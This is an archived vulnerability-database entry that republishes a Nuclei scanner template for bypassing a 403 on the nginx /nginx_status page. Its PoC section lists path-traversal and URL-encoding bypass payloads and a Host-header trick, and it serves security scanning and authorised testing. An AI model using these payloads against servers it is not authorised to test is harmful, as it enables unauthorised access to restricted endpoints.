---
title: 'nginx-status-403-bypass: Nginx Status Page - 403 Bypass'
cve: ''
severity: 低危
type: ''
vendor: f5
product: nginx
published: '2025-12-02'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nginx/nginx-status-403-bypass.yaml
biupoc_url: https://poc.biu.life/ti/-BVnzcwsS867ixxg64VkMZEhlZmlidF6DKP0zcK7-vKgZvu2_JLLCHYQvMQPYcwjnWlWcXyU_P_91J7glrh0UgvudSAS
references:
- https://s4e.io/tools/nginx-status-page-403-bypass-scanner
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.3
- https://github.com/projectdiscovery/nuclei-templates
- https://sapt.medium.com/bypassing-403-protection-to-get-pagespeed-admin-access-822fab64c0b3
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/nginx.html
- https://www.sprocketsecurity.com/blog/are-403-bypasses-worth-looking-for
---

# nginx-status-403-bypass: Nginx Status Page - 403 Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-BVnzcwsS867ixxg64VkMZEhlZmlidF6DKP0zcK7-vKgZvu2_JLLCHYQvMQPYcwjnWlWcXyU_P_91J7glrh0UgvudSAS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：nginx
- **收录日期**：2025-12-02
- **PoC 状态**：Public

## 描述

Detected an NGINX status disclosure and a 403 bypass that allowed unauthorized access to the /nginx_status endpoint.

## PoC

```yaml
id: nginx-status-403-bypass

info:
  name: Nginx Status Page - 403 Bypass
  author: pussycat0x
  severity: low
  description: |
    Detected an NGINX status disclosure and a 403 bypass that allowed unauthorized access to the /nginx_status endpoint.
  reference:
    - https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/nginx
  classification:
    cwe-id: CWE-22
  metadata:
    verified: true
    shodan-query: "server:nginx"
  tags: nginx,status,disclosure,bypass,misconfig,vuln

flow: http(1) && (http(2) || http (3))

http:
  - method: GET
    path:
      - "{{BaseURL}}/nginx_status"

    matchers:
      - type: dsl
        dsl:
          - "status_code == 403"
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"

    attack: clusterbomb
    payloads:
      paths:
        - "/../nginx_status"
        - "/./nginx_status"
        - "/.//nginx_status"
        - "/./..;/nginx_status"
        - "/%2e%2e/nginx_status"
        - "/./%252e%252e/nginx_status"
        - "/./%6e%67%69%6e%78_%73%74%61%74%75%73"
        - "/;/nginx_status"
        - "/./?/nginx_status"
        - "/./nginx_status;"
        - "/./nginx_status%20"
        - "/./nginx_status/"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "Active connections:")'
        condition: and

  - raw:
      - |
        GET /nginx_status HTTP/1.1
        Host: localhost

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "Active connections:")'
        condition: and
# digest: 490a00463044022064a479baed433cf7d60d6060dca86500a6b70de9caf6b859240e1787c6b2fd7a0220130c69d75bfe7868e8a01ecb8a2364438dad17f4dd6ebc56b93a1c7868a1dcf3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nginx-status-403-bypass-nginx-status-page-403-bypass.yaml`](../../pocs/2025/2025_nginx-status-403-bypass-nginx-status-page-403-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nginx/nginx-status-403-bypass.yaml
- https://s4e.io/tools/nginx-status-page-403-bypass-scanner
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.3
- https://github.com/projectdiscovery/nuclei-templates
- https://sapt.medium.com/bypassing-403-protection-to-get-pagespeed-admin-access-822fab64c0b3
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/nginx.html
- https://www.sprocketsecurity.com/blog/are-403-bypasses-worth-looking-for
